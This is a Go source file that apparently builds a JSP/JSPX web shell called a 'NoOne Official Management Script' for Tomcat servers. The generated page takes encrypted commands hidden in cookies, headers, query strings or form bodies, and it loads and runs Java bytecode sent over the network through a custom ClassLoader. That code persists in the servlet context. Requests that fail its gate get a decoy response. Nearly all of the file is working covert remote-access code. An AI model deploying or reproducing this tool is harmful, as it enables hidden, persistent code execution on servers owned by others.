package hooks

import (
	"fmt"
	"strings"

	"noone/internal/comm/traffic"
)

func compactJavaSource(source string) string {
	var out strings.Builder
	for _, line := range strings.Split(source, "\n") {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" {
			continue
		}
		out.WriteString(trimmed)
		out.WriteByte('\n')
	}
	return out.String()
}

func formatJavaStringArray(items []string, quote func(string) string) string {
	if len(items) == 0 {
		return "new String[0]"
	}
	var b strings.Builder
	b.WriteString("new String[]{")
	for i, s := range items {
		if i > 0 {
			b.WriteString(", ")
		}
		b.WriteString(quote(s))
	}
	b.WriteByte('}')
	return b.String()
}

func flattenMatchRules(rules []traffic.MatchRule) []string {
	out := make([]string, 0, len(rules)*4)
	for _, r := range rules {
		out = append(out,
			strings.ToLower(strings.TrimSpace(r.Location)),
			r.Name,
			strings.ToLower(strings.TrimSpace(r.Op)),
			r.Value,
		)
	}
	return out
}

func flattenHeaderPairs(headers map[string]string) []string {
	pairs := sortedHeaderPairs(headers)
	out := make([]string, 0, len(pairs)*2)
	for _, kv := range pairs {
		out = append(out, kv[0], kv[1])
	}
	return out
}

const javaMatchMethods = `private static boolean nnMatchVal(String actual, String op, String expected) {
if ("exists".equals(op)) return actual != null && actual.length() > 0;
if (actual == null) return false;
return "exact".equals(op) ? actual.equals(expected) : "prefix".equals(op) ? actual.startsWith(expected) : "contains".equals(op) && actual.contains(expected);
}
`

const javaPairMethods = `private static Map<String, List<String>> nnValues(String raw, String separator, boolean query) {
Map<String, List<String>> out = new HashMap<String, List<String>>();
if (raw == null || raw.length() == 0) return out;
String[] parts = raw.split(separator);
for (int index = 0; index < parts.length; index++) {
String part = parts[index];
if (part.length() == 0) continue;
int equal = part.indexOf('=');
if (equal <= 0 && !query) continue;
String key = equal >= 0 ? part.substring(0, equal) : part, value = equal >= 0 ? part.substring(equal + 1) : "";
if (query) try {
key = java.net.URLDecoder.decode(key, "UTF-8");
value = java.net.URLDecoder.decode(value, "UTF-8");
} catch (Exception ignored) { continue; }
else { key = key.trim(); value = value.trim(); }
if (key.length() == 0) continue;
List<String> values = out.get(key);
if (values == null) { values = new ArrayList<String>(); out.put(key, values); }
values.add(value);
}
return out;
}

private static Map<String, List<String>> nnCookies(String raw) { return nnValues(raw, ";", false); }
private static Map<String, List<String>> nnQuery(String raw) { return nnValues(raw, "&", true); }
`

const javaAnchorMethods = `private static int nnFind(byte[] hay, byte[] needle, int from) {
    if (needle.length == 0) return from;
    int max = hay.length - needle.length;
    for (int i = from; i <= max; i++) {
        int j = 0;
        while (j < needle.length && hay[i + j] == needle[j]) j++;
        if (j == needle.length) return i;
    }
    return -1;
}

private static byte[] nnAnchored(byte[] body, String left, String right) {
    if (body == null) return null;
    if (left.length() == 0 && right.length() == 0) return body;
    int start = 0;
    if (left.length() > 0) {
        byte[] lb = nnUTF8Bytes(left);
        int idx = nnFind(body, lb, 0);
        if (idx < 0) return null;
        start = idx + lb.length;
    }
    if (right.length() == 0) {
        return nnSlice(body, start, body.length);
    }
    byte[] rb = nnUTF8Bytes(right);
    int end = nnFind(body, rb, start);
    if (end < 0) return null;
    return nnSlice(body, start, end);
}
`

const javaMultipartMethods = `private static byte[] nnMultipart(byte[] body, String rawCT, String fieldName) {
    if (body == null || rawCT == null) return null;
    String lower = rawCT.toLowerCase(Locale.ENGLISH);
    int bIdx = lower.indexOf("boundary=");
    if (bIdx < 0) return null;
    String bPart = rawCT.substring(bIdx + 9).trim();
    String boundary;
    if (bPart.startsWith("\"")) {
        int endQ = bPart.indexOf('"', 1);
        if (endQ < 0) return null;
        boundary = bPart.substring(1, endQ);
    } else {
        int semi = bPart.indexOf(';');
        boundary = (semi >= 0 ? bPart.substring(0, semi) : bPart).trim();
    }
    if (boundary.length() == 0) return null;
    byte[] delim = nnUTF8Bytes("--" + boundary);
    byte[] sep = new byte[]{'\r', '\n', '\r', '\n'};
    int pos = nnFind(body, delim, 0);
    while (pos >= 0) {
        int partStart = pos + delim.length;
        if (partStart + 1 < body.length && body[partStart] == '-' && body[partStart + 1] == '-') break;
        if (partStart + 1 < body.length && body[partStart] == '\r' && body[partStart + 1] == '\n') partStart += 2;
        int nextPos = nnFind(body, delim, partStart);
        if (nextPos < 0) break;
        int partEnd = nextPos;
        if (partEnd >= 2 && body[partEnd - 2] == '\r' && body[partEnd - 1] == '\n') partEnd -= 2;
        int hdrEnd = nnFind(body, sep, partStart);
        if (hdrEnd >= 0 && hdrEnd < partEnd) {
            String hdr = nnUTF8String(body, partStart, hdrEnd - partStart);
            if (java.util.regex.Pattern.compile("(?i)(?:^|[;\\s])name\\s*=\\s*\"" + java.util.regex.Pattern.quote(fieldName) + "\"").matcher(hdr).find()) {
                return nnSlice(body, hdrEnd + 4, partEnd);
            }
        }
        pos = nextPos;
    }
    return null;
}
`

const javaBaseCodecMethods = `private static byte[] nnUTF8Bytes(String value) {
try { return value.getBytes("UTF-8"); } catch (Exception failure) { throw new RuntimeException(failure); }
}

private static String nnUTF8String(byte[] value, int offset, int length) {
try { return new String(value, offset, length, "UTF-8"); } catch (Exception failure) { throw new RuntimeException(failure); }
}

private static byte[] nnSlice(byte[] source, int from, int to) {
    if (source == null || from < 0 || to < from || to > source.length) return null;
    byte[] out = new byte[to - from];
    System.arraycopy(source, from, out, 0, out.length);
    return out;
}

private static byte[] nnHexDecode(String text) {
if (text == null || (text.length() & 1) != 0) return null;
byte[] out = new byte[text.length() / 2];
for (int i = 0; i < out.length; i++) {
int hi = Character.digit(text.charAt(i * 2), 16), lo = Character.digit(text.charAt(i * 2 + 1), 16);
if (hi < 0 || lo < 0) return null;
out[i] = (byte) ((hi << 4) | lo);
}
return out;
}
`

const javaB64DecodeMethods = `private static int nnB64Value(char c, boolean url) {
if (c >= 'A' && c <= 'Z') return c - 'A';
if (c >= 'a' && c <= 'z') return c - 'a' + 26;
if (c >= '0' && c <= '9') return c - '0' + 52;
return c == (url ? '-' : '+') ? 62 : c == (url ? '_' : '/') ? 63 : -1;
}

private static byte[] nnB64Decode(String value, boolean url) {
    if (value == null) return null;
    int padding = 0;
    while (padding < value.length() && value.charAt(value.length() - padding - 1) == '=') padding++;
    if (padding > 2) return null;
    int core = value.length() - padding;
    int remainder = core % 4;
    if (remainder == 1) return null;
    if (padding > 0 && (value.length() % 4 != 0 || padding != (4 - remainder) % 4)) return null;
    java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream(core * 3 / 4 + 2);
    int accumulator = 0;
    int bits = 0;
    for (int i = 0; i < core; i++) {
        int digit = nnB64Value(value.charAt(i), url);
        if (digit < 0) return null;
        accumulator = (accumulator << 6) | digit;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out.write((accumulator >>> bits) & 0xFF);
            accumulator &= (1 << bits) - 1;
        }
    }
    if (accumulator != 0) return null;
    return out.toByteArray();
}
`

const javaB64EncodeMethod = `private static byte[] nnB64Encode(byte[] raw, boolean url) {
    String alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789" + (url ? "-_" : "+/");
    java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream((raw.length + 2) / 3 * 4);
    for (int i = 0; i < raw.length; i += 3) {
        int remaining = raw.length - i;
        int a = raw[i] & 0xFF;
        int b = remaining > 1 ? raw[i + 1] & 0xFF : 0;
        int c = remaining > 2 ? raw[i + 2] & 0xFF : 0;
        out.write(alphabet.charAt(a >>> 2));
        out.write(alphabet.charAt(((a & 3) << 4) | (b >>> 4)));
        if (remaining > 1) out.write(alphabet.charAt(((b & 15) << 2) | (c >>> 6)));
        else if (!url) out.write('=');
        if (remaining > 2) out.write(alphabet.charAt(c & 63));
        else if (!url) out.write('=');
    }
    return out.toByteArray();
}
`

const javaHexEncodeMethod = `private static byte[] nnHexEncode(byte[] raw) {
String hex = "0123456789abcdef";
byte[] out = new byte[raw.length * 2];
for (int i = 0; i < raw.length; i++) {
int v = raw[i] & 255;
out[i * 2] = (byte) hex.charAt(v >>> 4);
out[i * 2 + 1] = (byte) hex.charAt(v & 15);
}
return out;
}
`

const javaCodecDispatchMethods = `private static byte[] nnDecode(byte[] raw, int encoding) {
if (raw == null) return null;
if (encoding == 0) return raw;
String text = nnUTF8String(raw, 0, raw.length).trim();
if (text.length() == 0) return null;
if (encoding == 1 || encoding == 2) {
if (encoding == 2 && (text.indexOf('+') >= 0 || text.indexOf('/') >= 0)) return null;
return nnB64Decode(text, encoding == 2);
}
return nnHexDecode(text);
}

private static byte[] nnEncode(byte[] raw, int encoding) {
if (raw == null) return null;
if (encoding == 0) return raw;
if (encoding == 1 || encoding == 2) return nnB64Encode(raw, encoding == 2);
return nnHexEncode(raw);
}
`

func JavaTrafficHelperMethods() string {
	return javaMatchMethods + javaPairMethods + javaAnchorMethods + javaMultipartMethods +
		javaBaseCodecMethods + javaB64DecodeMethods + javaB64EncodeMethod + javaHexEncodeMethod + javaCodecDispatchMethods
}

func JavaTrafficHelperMethodsFor(tp traffic.TrafficProfile) string {
	var methods strings.Builder
	methods.WriteString(javaBaseCodecMethods)
	if tp.Request.Encoding == traffic.EncodingBase64 || tp.Request.Encoding == traffic.EncodingBase64URL {
		methods.WriteString(javaB64DecodeMethods)
	}
	if tp.Response.Encoding == traffic.EncodingBase64 || tp.Response.Encoding == traffic.EncodingBase64URL {
		methods.WriteString(javaB64EncodeMethod)
	}
	if tp.Response.Encoding == traffic.EncodingHex {
		methods.WriteString(javaHexEncodeMethod)
	}
	if len(tp.Request.Match) > 0 {
		methods.WriteString(javaMatchMethods)
	}
	needsPairs := tp.Request.Carrier.Type == traffic.CarrierFormField || tp.Request.Carrier.Type == traffic.CarrierCookie || tp.Request.Carrier.Type == traffic.CarrierQuery
	for _, rule := range tp.Request.Match {
		needsPairs = needsPairs || rule.Location == "query" || rule.Location == "cookie"
	}
	if needsPairs {
		methods.WriteString(javaPairMethods)
	}
	if tp.Request.Carrier.Type == traffic.CarrierTemplate || tp.Request.Carrier.Type == traffic.CarrierMultipartField {
		methods.WriteString(javaAnchorMethods)
	}
	if tp.Request.Carrier.Type == traffic.CarrierMultipartField {
		methods.WriteString(javaMultipartMethods)
	}
	return methods.String()
}

const javaMatchRulesMethod = `private static boolean nnMatchList(List<String> values, String op, String expected) {
if (values == null) return false;
for (int index = 0; index < values.size(); index++) if (nnMatchVal(values.get(index), op, expected)) return true;
return false;
}

private static boolean nnMatchRules(HttpServletRequest request, String rawCT, Map<String, List<String>> cookies, Map<String, List<String>> query, boolean isStream) {
for (int index = 0; index + 3 < NN_Q_MATCH.length; index += 4) {
String location = NN_Q_MATCH[index], name = NN_Q_MATCH[index + 1], op = NN_Q_MATCH[index + 2], expected = NN_Q_MATCH[index + 3];
List<String> values = new ArrayList<String>();
if ("header".equals(location)) {
Enumeration<String> headers = request.getHeaders(name);
while (headers != null && headers.hasMoreElements()) values.add(headers.nextElement());
} else if ("query".equals(location)) values = query.get(name);
else if ("cookie".equals(location)) values = cookies.get(name);
else if ("content_type".equals(location)) { if (isStream) continue; values.add(rawCT); }
else if ("path".equals(location)) values.add(request.getRequestURI());
if (!nnMatchList(values, op, expected)) return false;
}
return true;
}
`

type javaPageFormat struct {
	profile     string
	filename    string
	header      string
	declSep     string
	footer      string
	quoteString func(string) string
	guides      func() (string, string)
}

var (
	javaJSPFormat = javaPageFormat{
		profile:     "jsp",
		filename:    "noone.jsp",
		header:      `<%@ page trimDirectiveWhitespaces="true" import="java.io.*,java.util.*" %><%!`,
		declSep:     `%><%`,
		footer:      `%>`,
		quoteString: QuoteScriptBlockDoubleString,
		guides:      javaJSPGuides,
	}
	javaJSPXFormat = javaPageFormat{
		profile:     "jspx",
		filename:    "noone.jspx",
		header:      `<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0"><jsp:directive.page contentType="text/html;charset=UTF-8" import="java.io.*,java.util.*" pageEncoding="UTF-8"/><jsp:output omit-xml-declaration="yes"/><jsp:declaration><![CDATA[`,
		declSep:     `]]></jsp:declaration><jsp:scriptlet><![CDATA[`,
		footer:      `]]></jsp:scriptlet></jsp:root>`,
		quoteString: QuoteJSPXDoubleString,
		guides:      javaJSPXGuides,
	}
)

func GenerateJavaJSPWithTrafficProfile(pskHex, keyTag, siteBaseIDHex string, tp traffic.TrafficProfile) (*BuildResult, error) {
	return generateJavaPageWithTrafficProfile(javaJSPFormat, pskHex, keyTag, siteBaseIDHex, tp)
}

func GenerateJavaJSPXWithTrafficProfile(pskHex, keyTag, siteBaseIDHex string, tp traffic.TrafficProfile) (*BuildResult, error) {
	return generateJavaPageWithTrafficProfile(javaJSPXFormat, pskHex, keyTag, siteBaseIDHex, tp)
}

func generateJavaPageWithTrafficProfile(format javaPageFormat, pskHex, keyTag, siteBaseIDHex string, tp traffic.TrafficProfile) (*BuildResult, error) {
	quote := format.quoteString
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)
	encodingCodes := map[string]int{traffic.EncodingRaw: 0, traffic.EncodingBase64: 1, traffic.EncodingBase64URL: 2, traffic.EncodingHex: 3}
	responseSizeCheck := "false"
	if tp.Response.Carrier.Type == traffic.CarrierHeader || tp.Response.Carrier.Type == traffic.CarrierCookie {
		responseSizeCheck = fmt.Sprintf("nnEnc.length > %d", traffic.MaxNonBodyCarrierBytes)
	}
	requestExtract := `byte[] rawBody = nnReadBody(request);
if (rawBody != null) nnCarrier = rawBody;`
	switch tp.Request.Carrier.Type {
	case traffic.CarrierTemplate:
		requestExtract = fmt.Sprintf(`byte[] rawBody = nnReadBody(request);
if (rawBody != null) nnCarrier = nnAnchored(rawBody, %s, %s);`, quote(tp.Request.Carrier.LeftAnchor), quote(tp.Request.Carrier.RightAnchor))
	case traffic.CarrierFormField:
		requestExtract = `byte[] rawBody = nnReadBody(request);
if (rawBody != null) {
List<String> values = nnQuery(nnUTF8String(rawBody, 0, rawBody.length)).get(NN_Q_FIELD);
if (values != null && values.size() > 0) nnCarrier = nnUTF8Bytes(values.get(0));
}`
	case traffic.CarrierMultipartField:
		requestExtract = `byte[] rawBody = nnReadBody(request);
if (rawBody != null) nnCarrier = nnMultipart(rawBody, nnRawCT, NN_Q_FIELD);`
	case traffic.CarrierHeader:
		requestExtract = `String value = request.getHeader(NN_Q_FIELD);
if (value != null && value.length() <= NN_MAX_NON_BODY) nnCarrier = nnUTF8Bytes(value);`
	case traffic.CarrierCookie:
		requestExtract = `List<String> values = nnCookies.get(NN_Q_FIELD);
if (values != null && values.size() > 0 && values.get(0).length() <= NN_MAX_NON_BODY) nnCarrier = nnUTF8Bytes(values.get(0));`
	case traffic.CarrierQuery:
		requestExtract = `List<String> values = nnQuery.get(NN_Q_FIELD);
if (values != null && values.size() > 0 && values.get(0).length() <= NN_MAX_NON_BODY) nnCarrier = nnUTF8Bytes(values.get(0));`
	}
	responseOutput := `nnBody = nnEnc;`
	templateConcatMethod := ""
	if tp.Response.Carrier.Type == traffic.CarrierTemplate {
		responseOutput = `nnBody = nnConcat3(nnUTF8Bytes(NN_S_PREFIX), nnEnc, nnUTF8Bytes(NN_S_SUFFIX));`
		templateConcatMethod = `private static byte[] nnConcat3(byte[] a, byte[] b, byte[] c) {
byte[] r = new byte[a.length + b.length + c.length];
System.arraycopy(a, 0, r, 0, a.length);
System.arraycopy(b, 0, r, a.length, b.length);
System.arraycopy(c, 0, r, a.length + b.length, c.length);
return r;
}`
	} else if tp.Response.Carrier.Type == traffic.CarrierHeader {
		responseOutput = `response.setHeader(NN_S_FIELD, nnUTF8String(nnEnc, 0, nnEnc.length));`
	} else if tp.Response.Carrier.Type == traffic.CarrierCookie {
		responseOutput = `response.addHeader("Set-Cookie", NN_S_FIELD + "=" + nnUTF8String(nnEnc, 0, nnEnc.length) + "; Path=/; HttpOnly");`
	}
	requestDecodeExpr := `nnCarrier`
	switch tp.Request.Encoding {
	case traffic.EncodingBase64:
		requestDecodeExpr = `nnCarrier == null ? null : nnB64Decode(nnUTF8String(nnCarrier, 0, nnCarrier.length).trim(), false)`
	case traffic.EncodingBase64URL:
		requestDecodeExpr = `nnCarrier == null ? null : nnB64Decode(nnUTF8String(nnCarrier, 0, nnCarrier.length).trim(), true)`
	case traffic.EncodingHex:
		requestDecodeExpr = `nnCarrier == null ? null : nnHexDecode(nnUTF8String(nnCarrier, 0, nnCarrier.length).trim())`
	}
	responseEncodeExpr := `nnBinaryOut`
	switch tp.Response.Encoding {
	case traffic.EncodingBase64:
		responseEncodeExpr = `nnB64Encode(nnBinaryOut, false)`
	case traffic.EncodingBase64URL:
		responseEncodeExpr = `nnB64Encode(nnBinaryOut, true)`
	case traffic.EncodingHex:
		responseEncodeExpr = `nnHexEncode(nnBinaryOut)`
	}
	responseHeadersLoop := ""
	if len(tp.Response.Headers) > 0 {
		responseHeadersLoop = "for (int i = 0; i + 1 < NN_S_HEADERS.length; i += 2) response.setHeader(NN_S_HEADERS[i], NN_S_HEADERS[i + 1]);"
	}
	cacheControlLine := ""
	if !hasCacheControlHeader(tp.Response.Headers) {
		cacheControlLine = `response.setHeader("Cache-Control", "no-store");`
	}
	respCTLine := ""
	if tp.Response.ContentType != "" {
		respCTLine = "response.setContentType(" + quote(tp.Response.ContentType) + ");"
	}
	fbCTLine := ""
	if tp.Response.FallbackContentType != "" {
		fbCTLine = "response.setContentType(" + quote(tp.Response.FallbackContentType) + ");"
	}
	needsBody := traffic.IsBodyCarrier(tp.Request.Carrier.Type)
	bodyMethod := ""
	if needsBody {
		bodyMethod = `private static byte[] nnReadBody(HttpServletRequest request) throws Exception {
int declared = request.getContentLength();
if (declared > NN_MAX_REQ_BYTES) return null;
ByteArrayOutputStream output = new ByteArrayOutputStream();
InputStream input = request.getInputStream();
byte[] buffer = new byte[8192];
int count, total = 0;
while ((count = input.read(buffer)) >= 0) {
total += count;
if (total > NN_MAX_REQ_BYTES) return null;
output.write(buffer, 0, count);
}
return output.toByteArray();
}`
	}
	requestRuleCheck := "if (nnGateOk) nnGateOk = nnMatchRules(request, nnRawCT, nnCookies, nnQuery, nnIsStream);"
	matchMethods := javaMatchRulesMethod
	if len(tp.Request.Match) == 0 {
		requestRuleCheck = ""
		matchMethods = ""
	}
	requestContentTypeCheck := ""
	if reqCT != "" {
		quotedContentType := quote(reqCT)
		requestContentTypeCheck = fmt.Sprintf(`if (nnGateOk && %s.length() > 0) {
	String nnMedia = nnRawCT == null ? "" : nnRawCT;
	int nnSemi = nnMedia.indexOf(';');
	if (nnSemi >= 0) nnMedia = nnMedia.substring(0, nnSemi);
	nnGateOk = %s.equalsIgnoreCase(nnMedia.trim());
}`, quotedContentType, quotedContentType)
	}

	needsPairs := strings.Contains(JavaTrafficHelperMethodsFor(tp), "nnCookies")
	cookieCode, queryCode := "null", "null"
	if needsPairs {
		cookieCode, queryCode = "nnCookies(request.getHeader(\"Cookie\"))", "nnQuery(request.getQueryString())"
	}
	requestField := "private static final String NN_Q_FIELD = " + quote(tp.Request.Carrier.FieldName) + ";"
	matchConstants := "private static final String[] NN_Q_MATCH = " + formatJavaStringArray(flattenMatchRules(tp.Request.Match), quote) + ";"
	if len(tp.Request.Match) == 0 {
		matchConstants = ""
	}
	if traffic.IsBodyCarrier(tp.Request.Carrier.Type) && tp.Request.Carrier.Type != traffic.CarrierFormField && tp.Request.Carrier.Type != traffic.CarrierMultipartField {
		requestField = ""
	}
	requestLimits := "private static final int NN_MAX_NON_BODY = " + fmt.Sprintf("%d", traffic.MaxNonBodyCarrierBytes) + ";"
	if traffic.IsBodyCarrier(tp.Request.Carrier.Type) {
		requestLimits = ""
	}
	responseField := ""
	responseTemplate := ""
	if tp.Response.Carrier.Type == traffic.CarrierHeader || tp.Response.Carrier.Type == traffic.CarrierCookie {
		responseField = "private static final String NN_S_FIELD = " + quote(tp.Response.Carrier.FieldName) + ";\n"
	} else if tp.Response.Carrier.Type == traffic.CarrierTemplate {
		responseTemplate = "private static final String NN_S_PREFIX = " + quote(respPrefix) + ";\nprivate static final String NN_S_SUFFIX = " + quote(respSuffix) + ";\n"
	}

	formatArguments := []interface{}{
		format.header,
		quote(pskHex),
		quote(siteBaseIDHex),
		keyTag,
		traffic.MaxWireFrameBytes,
		requestLimits,
		tp.MaxEncodedRequestBytes(),
		matchConstants,
		requestField,
		encodingCodes[tp.Request.Encoding],
		tp.Response.StatusCode,
		formatJavaStringArray(flattenHeaderPairs(tp.Response.Headers), quote),
		responseField,
		responseTemplate,
		quote(tp.Response.Carrier.Type),
		quote(tp.Response.Encoding),
		quote(respPrefix),
		quote(respSuffix),
		tp.Response.StatusCode,
		tp.Response.FallbackStatus,
		quote(tp.Response.FallbackBody),
		compactJavaSource(matchMethods),
		compactJavaSource(javaBootstrapTemplate),
		compactJavaSource(JavaTrafficHelperMethodsFor(tp)),
		templateConcatMethod,
		bodyMethod,
		format.declSep,
		cookieCode, queryCode,
		quote(tp.Request.Method),
	}
	formatArguments = append(formatArguments, requestContentTypeCheck, requestRuleCheck, requestExtract, requestDecodeExpr, responseEncodeExpr, responseSizeCheck, cacheControlLine, responseHeadersLoop, respCTLine, responseOutput, fbCTLine, format.footer)
	content := fmt.Sprintf(`%s
// NoOne Official Management Script for Java (Tomcat 9 javax.servlet & Tomcat 10 jakarta.servlet) with compiled TrafficProfile.
private static final String NN_PSK_HEX = %s;
private static final String NN_SITE_BASE_ID_HEX = %s;
private static final String NN_ATTR_KEY = "noone.connector.%s";
private static final String NN_HOST_HOOK_ATTR = NN_ATTR_KEY + ".host_hook";
private static final String NN_STREAM_ATTR = NN_ATTR_KEY + ".stream_bridge";
private static final int NN_TRACK_JSP = 64;
private static final int NN_TRACK_JAKARTA_JSP = 128;
private static final int NN_MAX_WIRE_FRAME = %d;
%sprivate static final int NN_MAX_REQ_BYTES = %d;
%s
%s
private static final int NN_Q_ENC = %d;
private static final int NN_S_STATUS = %d;
private static final String[] NN_S_HEADERS = %s;
%s%sprivate static final Object[] NN_DUPLEX_FMT = new Object[]{%s, %s, %s, %s, NN_S_HEADERS, Integer.valueOf(%d)};
private static final int NN_FB_STATUS = %d;
private static final String NN_FB_BODY = %s;
private static final Object NN_LOCK = new Object();

private static byte[] nnHexToBytes(String hex) { return nnHexDecode(hex); }

private static boolean nnJakartaRequest(Class<?> type) {
    if (type == null) return false;
    Class<?>[] interfaces = type.getInterfaces();
    for (int i = 0; i < interfaces.length; i++) {
        if (interfaces[i].getName().startsWith("jakarta.servlet.") || nnJakartaRequest(interfaces[i])) return true;
    }
    return nnJakartaRequest(type.getSuperclass());
}

private static byte[] nnInvoke(Object connector, byte[] wire, int nowSec) {
    byte[][] holder = new byte[1][];
    boolean handled = connector.equals(new Object[]{wire, holder, Integer.valueOf(nowSec)});
    return handled ? holder[0] : null;
}

private static boolean nnBridge(Object bridge, Object[] command) {
return bridge.equals(command);
}

private static final class NNBridgeLoader extends ClassLoader {
NNBridgeLoader(ClassLoader parent) { super(parent); }
Class<?> define(String name, byte[] bytecode) { return defineClass(name, bytecode, 0, bytecode.length); }
}

private static final class NNHostHook {
private final ServletContext application;
NNHostHook(ServletContext application) { this.application = application; }
public boolean equals(Object value) {
if (!(value instanceof Object[])) return false;
Object[] args = (Object[]) value;
if (args.length == 0 || !(args[0] instanceof String)) return false;
Object previous = application.getAttribute(NN_STREAM_ATTR);
if ("uninstall_bridge".equals(args[0])) {
application.removeAttribute(NN_STREAM_ATTR);
return previous == null || previous.equals(new Object[]{"shutdown"});
}
if (!"install_bridge".equals(args[0]) || args.length < 4 || !(args[1] instanceof String) || !(args[2] instanceof byte[])) return false;
try {
ClassLoader parent = getClass().getClassLoader();
if (parent == null) parent = Thread.currentThread().getContextClassLoader();
Object bridge = new NNBridgeLoader(parent).define((String) args[1], (byte[]) args[2]).newInstance();
if (!bridge.equals(new Object[]{"init", args[3]})) return false;
application.setAttribute(NN_STREAM_ATTR, bridge);
if (previous != null) previous.equals(new Object[]{"shutdown"});
return true;
} catch (Throwable failed) { return false; }
}
}

private static Object nnHostHook(ServletContext application) {
Object hostHook = application.getAttribute(NN_HOST_HOOK_ATTR);
if (hostHook != null) return hostHook;
synchronized (NN_LOCK) {
hostHook = application.getAttribute(NN_HOST_HOOK_ATTR);
if (hostHook == null) {
hostHook = new NNHostHook(application);
application.setAttribute(NN_HOST_HOOK_ATTR, hostHook);
}
}
return hostHook;
}

%s
%s
%s
%s
%s
%s
byte[] nnBinaryOut = null;
String nnRawCT = request.getContentType();
Map<String, List<String>> nnCookies = %s;
Map<String, List<String>> nnQuery = %s;
Object nnStreamBridge = application.getAttribute(NN_STREAM_ATTR);
boolean nnIsStream = nnStreamBridge != null && nnBridge(nnStreamBridge, new Object[]{"is_stream", request});
boolean nnGateOk = nnIsStream;
if (!nnIsStream) {
    nnGateOk = %s.equalsIgnoreCase(request.getMethod());
    %s
}
%s
if (nnIsStream && nnGateOk) {
    nnBridge(nnStreamBridge, new Object[]{"handle", request, response});
    return;
}
if (!nnIsStream && nnGateOk) {
    byte[] nnCarrier = null;
    %s
    byte[] nnWire = %s;
    if (nnWire != null && nnWire.length <= NN_MAX_WIRE_FRAME) {
        try {
            boolean nnDuplexUp = nnWire.length >= 24 && (nnWire[2] & 255) == 0x3F && (nnWire[3] & 255) == 0x40;
            boolean nnDuplexFrame = nnWire.length >= 64 && (nnWire[3] & 0x40) != 0;
            byte[][] nnAck = new byte[1][];
            if (nnDuplexUp || nnDuplexFrame) {
                if (nnStreamBridge != null && nnBridge(nnStreamBridge,
                        new Object[]{"handle_duplex", nnWire, request, response, NN_DUPLEX_FMT, nnAck})) {
                    if (nnAck[0] == null) return;
                    nnBinaryOut = nnAck[0];
                }
            } else if (nnWire.length >= 64) {
                nnBinaryOut = nnBootstrapProcess(nnWire, request, application);
            }
        } catch (Throwable ignored) {
            nnBinaryOut = null;
        }
    }
}
if (nnBinaryOut != null) {
    byte[] nnEnc = %s;
    out.clearBuffer();
    response.resetBuffer();
    if (nnEnc == null || %s) {
        response.setStatus(500);
        return;
    }
    response.setStatus(NN_S_STATUS);
    %s
    %s
    %s
    byte[] nnBody = new byte[0];
    %s
    response.setContentLength(nnBody.length);
    OutputStream os = response.getOutputStream();
    if (nnBody.length > 0) os.write(nnBody);
    os.flush();
    return;
}
out.clearBuffer();
response.setStatus(NN_FB_STATUS);
%s
out.print(NN_FB_BODY);
%s
`, formatArguments...)

	content = compactJavaSource(content)
	deployGuide, rollbackGuide := format.guides()
	return &BuildResult{
		Runtime:       "java",
		Profile:       format.profile,
		Filename:      format.filename,
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   deployGuide,
		RollbackGuide: rollbackGuide,
		SHA256:        SHA256HexString(content),
	}, nil
}
